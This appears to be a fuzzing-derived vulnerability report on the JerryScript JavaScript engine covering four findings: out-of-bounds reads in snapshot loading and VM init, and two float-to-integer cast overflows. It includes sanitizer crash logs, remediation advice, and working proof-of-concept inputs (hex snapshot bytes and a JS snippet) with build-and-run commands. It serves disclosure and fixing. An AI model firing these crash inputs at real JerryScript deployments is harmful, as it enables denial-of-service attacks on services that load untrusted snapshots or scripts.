# jerryscript

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-125, CWE-681
**Upstream report**: [#5301](https://github.com/jerryscript-project/jerryscript/issues/5301), [#5302](https://github.com/jerryscript-project/jerryscript/issues/5302), [#5303](https://github.com/jerryscript-project/jerryscript/issues/5303), [#5304](https://github.com/jerryscript-project/jerryscript/issues/5304)
**Evidence type**: ASAN, UBSAN

---


## Finding 1: jerry_exec_snapshot snapshot deserialization lacks bounds checks on untrusted offset/length fields -> out-of-bounds read (SEGV / ASAN use-after-poison / DoS)

- **Severity**: high
- **CWE**: CWE-125
- **Sanitizer**: AddressSanitizer
- **Location**: `jerry-core/api/jerry-snapshot.c:915 (func_offsets dereference); snapshot_load_compiled_code:664/556/715; ecma/base/ecma-literal-storage.c:668/689/694; lit/lit-strings.c:284; lit/lit-magic-strings.c:211`

**Root cause.** jerry_exec_snapshot treats an untrusted buffer directly as a snapshot (header + function bytecode + literal table). It only checks func_index < number_of_funcs and lit_table_offset <= snapshot_size; it never validates that func_offsets[func_index] points into a valid bytecode region, nor that the bytecode size/refs fields and literal offset/length fields stay in bounds. The code then builds an ecma_compiled_code_t* via (snapshot_data_p + func_offset) and dereferences it, or performs memcpy/memcmp/looping reads using untrusted lengths in snapshot_load_compiled_code / ecma_snapshot_get_literal / lit_utf8_string_length / lit_is_utf8_string_magic, reading past the input buffer. ASAN marks the bytes beyond the actual input as poisoned (use-after-poison); huge or illegal offsets directly cause SEGV.

**Impact.** Any caller that passes untrusted bytes to jerry_exec_snapshot (e.g. loading user-uploaded or network-downloaded .jsn snapshots, embedded devices consuming pre-compiled bytecode) lets an attacker crash the process deterministically with a malformed snapshot of a few dozen bytes (SIGABRT/SEGV/SIGILL) — a denial of service. Because the flaw is an OOB read rather than a write, direct RCE is not realistic, but the OOB read feeds adjacent/uninitialized engine heap bytes into JS string/number literals; if the app later prints/logs/serializes those values it becomes a heap information-disclosure primitive and an oracle for further exploitation.

**Remediation.** Enforce strict bounds checks on every offset/length field at the jerry_exec_snapshot entry: (1) func_offsets[func_index] must be >= header size, aligned to sizeof(uint32_t), and func_offset + sizeof(ecma_compiled_code_t) <= snapshot_size; (2) bytecode size (<<JMEM_ALIGNMENT_LOG) and refs must not pass the end of the snapshot buffer; (3) lit_table_offset and literal length/offsets must lie in [0, snapshot_size); (4) fail with an error on any invalid field instead of continuing to parse. Make the parser length-aware with a hard size cap, mirroring the existing CBC_CODE_FLAGS/header validation.

**Reproduction.**

- PoC file: `crash_seed_seed_042_snap_funcoffset_oob.bin`
- Exit code: `134`

```
Running LLVMFuzzerInitialize ...
continue...
AddressSanitizer:DEADLYSIGNAL
=================================================================
==3332255==ERROR: AddressSanitizer: SEGV on unknown address 0x7b3c4d2c47f9 (pc 0x55d24492ea0a bp 0x7ffe58a6d2d0 sp 0x7ffe58a6d240 T0)
==3332255==The signal is caused by a READ memory access.
    #0 0x55d24492ea0a in jerry_exec_snapshot /src/jerryscript/jerry-core/api/jerry-snapshot.c:915:32
    #1 0x55d24492ac56 in fuzz_snapshot /src/jerryscript/harness.c:138:25
    #2 0x55d24492ac56 in LLVMFuzzerTestOneInput /src/jerryscript/harness.c:185:5
    #3 0x55d244b8dc99 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7
    #4 0x55d244b8da99 in LLVMFuzzerRunDriver /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c
    #5 0x55d244b8d63b in main /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:323:10
    #6 0x7f3b4fbced8f  (/lib/x86_64-linux-gnu/libc.so.6+0x29d8f) (BuildId: 22ca0a83a4004122e30a69b597be96e134068616)
    #7 0x7f3b4fbcee3f in __libc_start_main (/lib/x86_64-linux-gnu/libc.so.6+0x29e3f) (BuildId: 22ca0a83a4004122e30a69b597be96e134068616)
    #8 0x55d24484472d in _start (/work

==3332255==Register values:
rax = 0x00007b3c4d2c47f8  rbx = 0x000055d244c0335c  rcx = 0x0000000000000000  rdx = 0x0000000000000000  
rdi = 0x00007b3b4d2c4804  rsi = 0x0000000000000001  rbp = 0x00007ffe58a6d2d0  rsp = 0x00007ffe58a6d240  
 r8 = 0x0000000000000000   r9 = 0x0000000000000001  r10 = 0x00007b3b4d2c4810  r11 = 0xffff84c4b2d3b7fb  
r12 = 0x00007b3c4d2c47f4  r13 = 0x000055d244c02e08  r14 = 0x00000f6769a58902  r15 = 0x0000000000000001  
AddressSanitizer can not provide additional info.
SUMMARY: AddressSanitizer: SEGV /src/jerryscript/jerry-core/api/jerry-snapshot.c:915:32 in jerry_exec_snapshot
==3332255==ABORTING

```

**Reproducer command.**

```bash
# ============ 0) rebuild the POC ============
printf '534e41504a52525946000000000000004000000001000000f0ffffff0500010000300100260000000102020207000000470151013500df015600000000000000870000000100610000' | xxd -r -p > poc.bin   # SNAP prefix + malformed snapshot
# ============ 1) build (see top-level reproducer_build_instructions / reproducer_harness_c) ============
cmake -S . -B build -DENABLE_LTO=OFF -DJERRY_SNAPSHOT_EXEC=ON -DJERRY_SNAPSHOT_SAVE=ON \
      -DCMAKE_BUILD_TYPE=RelWithDebInfo -DCMAKE_C_COMPILER=clang \
      -DCMAKE_C_FLAGS="-fsanitize=address,undefined -fno-sanitize-recover=all -O1 -g"
cmake --build build --target jerry-core jerry-port -j$(nproc)
clang -fsanitize=fuzzer,address,undefined -fno-sanitize-recover=all -O1 -g -DJERRY_SNAPSHOT_EXEC=1 \
      -I jerry-core/include harness.c build/lib/libjerry-core.a build/lib/libjerry-port.a -lm -o jerry_fuzzer
# ============ 2) reproduce ============
./jerry_fuzzer poc.bin
```

---

## Finding 2: Malformed snapshot bytecode drives VM init stack-buffer-overflow read (vm_init_exec / vm.c:5190)

- **Severity**: high
- **CWE**: CWE-125
- **Sanitizer**: AddressSanitizer
- **Location**: `jerry-core/vm/vm.c:5190 in vm_init_exec (called from vm_run_global at jerry-snapshot.c:1024)`

**Root cause.** A malformed snapshot deserializes into bytecode whose register_end/literal_end fields are abnormal. During VM execution vm_init_exec uses these untrusted fields to compute literal_start_p and the register area (reading literal_end-range data at vm.c:5190), landing past the 24-byte 'shared' struct ([32,56)) on vm_run_global's stack frame; ASAN reports stack-buffer-overflow: READ of size 8 at offset 56, an OOB read of the stack variable. Root cause is the same: the deserializer never validates bytecode header fields (register_end/literal_end/argument_end), so an illegal layout propagates into VM init.

**Impact.** A single 122-byte malformed snapshot triggers an ASAN stack OOB read and aborts the process (DoS). The defect is a stack OOB read; if a related path used the same out-of-range address for a write (e.g. VM writing back to the register area) it could become a stack overflow write with higher impact. With current evidence the practical impact is DoS (ASAN abort).

**Remediation.** Validate the bytecode header fields during snapshot_load_compiled_code: register_end/literal_end/argument_end must satisfy 0 <= register_end <= literal_end <= a sane upper bound, and header_size + literal_end*sizeof(ecma_value_t) must not exceed code_size or the snapshot boundary; reject otherwise. Also add bounds assertions in vm_init_exec for the literal/register pointers.

**Reproduction.**

- PoC file: `crash_seed_seed_refine_124_snap_func.bin`
- Exit code: `134`

```
Running LLVMFuzzerInitialize ...
continue...
=================================================================
==3332328==ERROR: AddressSanitizer: stack-buffer-overflow on address 0x7b93a9dd00b8 at pc 0x55a7ebe1b663 bp 0x7ffe56133920 sp 0x7ffe56133918
READ of size 8 at 0x7b93a9dd00b8 thread T0
    #0 0x55a7ebe1b662 in vm_init_exec /src/jerryscript/jerry-core/vm/vm.c:5190:81
    #1 0x55a7ebdecd17 in vm_run /src/jerryscript/jerry-core/vm/vm.c:5330:3
    #2 0x55a7ebdec853 in vm_run_global /src/jerryscript/jerry-core/vm/vm.c:286:25
    #3 0x55a7ebc6c11a in jerry_exec_snapshot /src/jerryscript/jerry-core/api/jerry-snapshot.c:1024:15
    #4 0x55a7ebc67c56 in fuzz_snapshot /src/jerryscript/harness.c:138:25
    #5 0x55a7ebc67c56 in LLVMFuzzerTestOneInput /src/jerryscript/harness.c:185:5
    #6 0x55a7ebecac99 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7
    #7 0x55a7ebecaa99 in LLVMFuzzerRunDriver /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c
    #8 0x55a7ebeca63b in main /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:323:10
    #9 0x7f93abdb4d8f  (/lib/x86_64-linux-gnu/libc.so.6+0x29d8f) (BuildId: 22ca0a83a4004122e30a69b597be96e134068616)
    #10 0x7f93abdb4e3f in __libc_start_main (/lib/x86_64-linux-gnu/libc.so.6+0x29e3f) (BuildId: 22ca0a83a4004122e30a69b597be96e134068616)
    #11 0x55a7ebb8172d in _start (/work

Address 0x7b93a9dd00b8 is located in stack of thread T0 at offset 56 in frame
    #0 0x55a7ebdec517 in vm_run_global /src/jerryscript/jerry-core/vm/vm.c:258

  This frame has 1 object(s):
    [32, 56) 'shared' (line 272) <== Memory access at offset 56 overflows this variable
HINT: this may be a false positive if your program uses some custom stack unwind mechanism, swapcontext or vfork
      (longjmp and C++ exceptions *are* supported)
SUMMARY: AddressSanitizer: stack-buffer-overflow /src/jerryscript/jerry-core/vm/vm.c:5190:81 in vm_init_exec
Shadow
```

**Reproducer command.**

```bash
# ============ 0) rebuild the POC ============
printf '534e41504a5252594600000000000000680000000100000018000000060001000010030133000000010303040700000087000000300000005000015303012c02380100d1d05600008701000004000100101001013300000001010202a00000009a00015500000000070000000100680005007072696e74000000' | xxd -r -p > poc.bin   # SNAP prefix + malformed snapshot
# ============ 1) build (see top-level reproducer_build_instructions / reproducer_harness_c) ============
cmake -S . -B build -DENABLE_LTO=OFF -DJERRY_SNAPSHOT_EXEC=ON -DJERRY_SNAPSHOT_SAVE=ON \
      -DCMAKE_BUILD_TYPE=RelWithDebInfo -DCMAKE_C_COMPILER=clang \
      -DCMAKE_C_FLAGS="-fsanitize=address,undefined -fno-sanitize-recover=all -O1 -g"
cmake --build build --target jerry-core jerry-port -j$(nproc)
clang -fsanitize=fuzzer,address,undefined -fno-sanitize-recover=all -O1 -g -DJERRY_SNAPSHOT_EXEC=1 \
      -I jerry-core/include harness.c build/lib/libjerry-core.a build/lib/libjerry-port.a -lm -o jerry_fuzzer
# ============ 2) reproduce ============
./jerry_fuzzer poc.bin
```

---

## Finding 3: ecma_make_number_value casts out-of-range double directly to integer -> UBSAN float-cast-overflow (SIGILL)

- **Severity**: medium
- **CWE**: CWE-681
- **Sanitizer**: UndefinedBehaviorSanitizer (float-cast-overflow, trap mode)
- **Location**: `jerry-core/ecma/base/ecma-helpers-value.c:572 in ecma_make_number_value`

**Root cause.** ecma_make_number_value first does `ecma_integer_value_t integer_value = (ecma_integer_value_t) ecma_number;` when encoding a double into an ecma_value. When the double exceeds the representable integer range (e.g. 1e308, huge snapshot number literals), the cast is undefined behavior in C; with UBSAN in trap mode this executes __builtin_trap() and raises SIGILL. It is reached when snapshot deserialization parses number literals (IS_NUMBER branch of ecma_snapshot_get_literal).

**Impact.** With UBSAN/trap enabled in production, loading a snapshot containing an oversized number literal makes the engine process SIGILL-crash (DoS). In normal builds without UBSAN, x86-64 hardware converts the overflow to a fixed value like 0x8000000000000000/0x80000000, usually without crashing but yielding wrong numbers, which could bypass numeric checks or cause logic errors. Overall impact: DoS + numeric-semantics defect.

**Remediation.** Add a range check before the cast: only perform the integer conversion when `ecma_number <= ECMA_INTEGER_NUMBER_MAX && ecma_number >= ECMA_INTEGER_NUMBER_MIN`, otherwise go straight to the ecma_create_float_number branch. Fix the same pattern at js-lexer.c:2539 ((int32_t) num).

**Reproduction.**

- PoC file: `crash_refine_102_sigill_numbers.bin`
- Exit code: `132`

```
Running LLVMFuzzerInitialize ...
continue...

SIGILL auxiliary evidence (sighandler, ASLR disabled): sig=4(SIGILL) rip=0x5555556dc590 (offset 0x188590) -> llvm-symbolizer: __clang_trap_msg$Undefined Behavior Sanitizer$Floating-point to integer conversion overflowed @ ecma_make_number_value (ecma-helpers-value.c:572)
```

**Reproducer command.**

```bash
# ============ 0) rebuild the POC ============
printf '534e41504a5252594600000000000000f800000001000000180000001c0001000030010031000000010d15150700000087000000070100008701000007020000870200000703000087030000070400008704000007050000870500004f0600004f0700004f080000f01f000000000000f0010000100000004f090000470147024703470447054706470747084709470a470b470c510151025103510451055106510751085109510a510b510c34df013529df022c0ddf032c0edf042c0fdf053529df062c10df073500a211df0834a211df09350090129c13df0a2c14df0b9a01029903990499059906990799089909990a990bdf0c560000470a000001006100010062000100630001006400010065000100660001006700010068000100690001006a0001006b00030073756d006e861bf0f9210940000000b08ef00bc20000e0ddb7d5eb41ffffffffffff3f430000' | xxd -r -p > poc.bin   # SNAP prefix + malformed snapshot
# ============ 1) build (see top-level reproducer_build_instructions / reproducer_harness_c) ============
cmake -S . -B build -DENABLE_LTO=OFF -DJERRY_SNAPSHOT_EXEC=ON -DJERRY_SNAPSHOT_SAVE=ON \
      -DCMAKE_BUILD_TYPE=RelWithDebInfo -DCMAKE_C_COMPILER=clang \
      -DCMAKE_C_FLAGS="-fsanitize=address,undefined -fno-sanitize-recover=all -O1 -g"
cmake --build build --target jerry-core jerry-port -j$(nproc)
clang -fsanitize=fuzzer,address,undefined -fno-sanitize-recover=all -O1 -g -DJERRY_SNAPSHOT_EXEC=1 \
      -I jerry-core/include harness.c build/lib/libjerry-core.a build/lib/libjerry-port.a -lm -o jerry_fuzzer
# ============ 2) reproduce ============
./jerry_fuzzer poc.bin
```

---

## Finding 4: JS lexer lexer_construct_number_object casts oversized numeric literal with (int32_t) -> UBSAN float-cast-overflow (SIGILL)

- **Severity**: medium
- **CWE**: CWE-681
- **Sanitizer**: UndefinedBehaviorSanitizer (float-cast-overflow, trap mode)
- **Location**: `jerry-core/parser/js/js-lexer.c:2539 in lexer_construct_number_object`

**Root cause.** In lexer_construct_number_object, after converting a JS numeric literal to ecma_number, in an expression context it executes `int32_t int_num = (int32_t) num;` to try to fold the value into a CBC_PUSH_NUMBER_BYTE_RANGE immediate. When the literal exceeds the int32 range (e.g. 1e308, or huge numbers like 2**53), the double->int32 cast is undefined behavior; with UBSAN in trap mode this executes __builtin_trap() and raises SIGILL. This is triggered by completely valid JavaScript input, no malformed input needed.

**Impact.** Any application that feeds JS source containing an oversized numeric literal to JerryScript (jerry_parse/jerry_eval) will SIGILL-crash on UBSAN trap builds (DoS). On regular builds the hardware cast yields 0x80000000 and the `int_num == num` check usually prevents the fold, so semantic impact is limited; but on UBSAN trap builds (OSS-Fuzz default config) it is a stable DoS. This especially affects web/edge runtimes that take untrusted JS input.

**Remediation.** Before the cast check `num > INT32_MAX || num < INT32_MIN` (or compare the double exactly against the int32 range) and skip the int32 folding path when out of range, keeping the value as a float literal. Also guard the is_expr branch so the conversion is never executed on out-of-range values.

**Reproduction.**

- PoC file: `crash_seed_seed_refine_143_eval_numbers.bin`
- Exit code: `132`

```
Running LLVMFuzzerInitialize ...
continue...

SIGILL auxiliary evidence (sighandler, ASLR disabled): sig=4(SIGILL) rip=0x55555589bc7f (offset 0x347c7f) -> __clang_trap_msg$...Floating-point to integer conversion overflowed @ lexer_construct_number_object (js-lexer.c:2539)
```

**Reproducer command.**

```bash
# ============ 0) rebuild the POC ============
cat > poc.js <<'POCEOF'
EVALvar a = 0xFF ^ 0x0F; var b = 1 << 20; var c = 3.14159; var d = -1.5e10; a += b; var r = a * c + d; r;
POCEOF
# ============ 1) build (see top-level reproducer_build_instructions / reproducer_harness_c) ============
cmake -S . -B build -DENABLE_LTO=OFF -DJERRY_SNAPSHOT_EXEC=ON -DJERRY_SNAPSHOT_SAVE=ON \
      -DCMAKE_BUILD_TYPE=RelWithDebInfo -DCMAKE_C_COMPILER=clang \
      -DCMAKE_C_FLAGS="-fsanitize=address,undefined -fno-sanitize-recover=all -O1 -g"
cmake --build build --target jerry-core jerry-port -j$(nproc)
clang -fsanitize=fuzzer,address,undefined -fno-sanitize-recover=all -O1 -g -DJERRY_SNAPSHOT_EXEC=1 \
      -I jerry-core/include harness.c build/lib/libjerry-core.a build/lib/libjerry-port.a -lm -o jerry_fuzzer
# ============ 2) reproduce ============
./jerry_fuzzer poc.js
```

---
